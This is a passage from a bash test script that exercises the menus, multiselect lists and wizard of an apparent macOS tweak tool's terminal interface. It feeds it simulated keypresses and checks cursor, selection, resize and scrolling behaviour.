    result=$(env MACRIFT_NO_INIT=1 MACRIFT_THEME=dark TERM=xterm-256color \
        MACRIFT_DIR="$ROOT" TFG="$TFG" "$BASH" "$TFG/driver.sh" wizard_selection_probe 2>/dev/null)
    eq "wizard selection: $keys" "$result" "APPLY=$expected_apply RESET=$expected_reset"
done


_frame_geom "geometry: multiselect installed view" 2 "" "i down" multiselect_installed_probe
_frame_geom "geometry: multiselect scrolling" 2 "" "down" show_multiselect "Packages" Item{1..35}
printf 'enter\n' > "$TFG/keys"
ms_result=$(env MACRIFT_NO_INIT=1 MACRIFT_THEME=dark TERM=xterm-256color \
    MACRIFT_DIR="$ROOT" TFG="$TFG" "$BASH" "$TFG/driver.sh" multiselect_optional_probe 2>/dev/null)
eq "multiselect: gap removal preserves optional indices and notes" "$ms_result" "one~First note"

# Shrinking the terminal must preserve cursor and selected packages.
printf 'down\nresize\nenter\n' > "$TFG/keys"
resize_choice=$(env MACRIFT_NO_INIT=1 MACRIFT_THEME=dark TERM=xterm-256color \
    MACRIFT_DIR="$ROOT" TFG="$TFG" TFG_DEPTH=2 TFG_RESIZE_TEST=1 \
    "$BASH" "$TFG/driver.sh" show_menu "Resize" Item{1..30} Back 2>/dev/null)
eq "resize: menu preserves cursor" "$resize_choice" 2
printf 'space\nresize\nenter\n' > "$TFG/keys"
resize_selection=$(env MACRIFT_NO_INIT=1 MACRIFT_THEME=dark TERM=xterm-256color \
    MACRIFT_DIR="$ROOT" TFG="$TFG" TFG_DEPTH=2 TFG_RESIZE_TEST=1 \
    "$BASH" "$TFG/driver.sh" show_multiselect "Resize" one two 2>/dev/null)
eq "resize: multiselect preserves selection" "$resize_selection" two
printf 'space\nresize\nenter\n' > "$TFG/keys"
resize_wizard=$(env MACRIFT_NO_INIT=1 MACRIFT_THEME=dark TERM=xterm-256color \
    MACRIFT_DIR="$ROOT" TFG="$TFG" TFG_DEPTH=2 TFG_RESIZE_TEST=1 \
    "$BASH" "$TFG/driver.sh" wizard_selection_probe 2>/dev/null)
eq "resize: wizard preserves selection" "$resize_wizard" 'APPLY=1 RESET=0'

# Matching preferences have a distinct marker and remain outside bulk selection.
printf 'enter\n' > "$TFG/keys"
matching_out=$(env MACRIFT_NO_INIT=1 MACRIFT_THEME=dark TERM=xterm-256color \
    MACRIFT_DIR="$ROOT" TFG="$TFG" "$BASH" "$TFG/driver.sh" _tweak_wizard "Cat:0:6" 2>&1 >/dev/null | \
    LC_ALL=C perl -pe 's/\e\[[0-9;?]*[a-zA-Z]//g')
if printf '%s' "$matching_out" | grep -q '✓ Already matching'; then
    ok "wizard: matching value has a checkmark"
else
    no "wizard: matching value has a checkmark"
fi

# Cursor must stay visible when it moves past the viewport in a scrolling
# hidden-Back menu — the viewport skip for the trailing item used to apply to
# the last regular item too, letting the cursor walk off the bottom edge.
printf 'down\n%.0s' {1..35} > "$TFG/keys"
scroll_out=$(env MACRIFT_NO_INIT=1 MACRIFT_THEME=dark TERM=xterm-256color \
             MACRIFT_DIR="$ROOT" TFG="$TFG" TFG_DEPTH=2 TFG_TITLE="T" TFG_LINES=14 \
             "$BASH" "$TFG/driver.sh" show_menu "T" Item{1..30} "Back" 2>&1 >/dev/null | \
             LC_ALL=C perl -pe 's/\e\[[0-9;?]*[a-zA-Z]//g')
if printf '%s' "$scroll_out" | grep -q '▌ *Item30'; then
    ok "scroll: cursor stays visible at the bottom"
else
    no "scroll: cursor stays visible at the bottom" "cursor row for Item30 never rendered"
fi
# Decorative audit separators must not hide any tweak or consume cursor steps.
printf 'down\n%.0s' {1..35} > "$TFG/keys"
printf 'enter\n' >> "$TFG/keys"
wizard_scroll_out=$(env MACRIFT_NO_INIT=1 MACRIFT_THEME=dark TERM=xterm-256color \
    MACRIFT_DIR="$ROOT" TFG="$TFG" TFG_DEPTH=2 TFG_LINES=14 \
    "$BASH" "$TFG/driver.sh" wizard_scroll_probe 2>&1 >/dev/null | \
    LC_ALL=C perl -pe 's/\e\[[0-9;?]*[a-zA-Z]//g')
if grep -q '▌.*Row 30' <<< "$wizard_scroll_out"; then
    ok "wizard: scrolling reaches last tweak across audit separators"
else
    no "wizard: scrolling reaches last tweak across audit separators"
fi
rm -rf "$TFG"

printf '\n%d passed, %d failed\n' "$pass" "$fail"
[[ $fail -eq 0 ]]
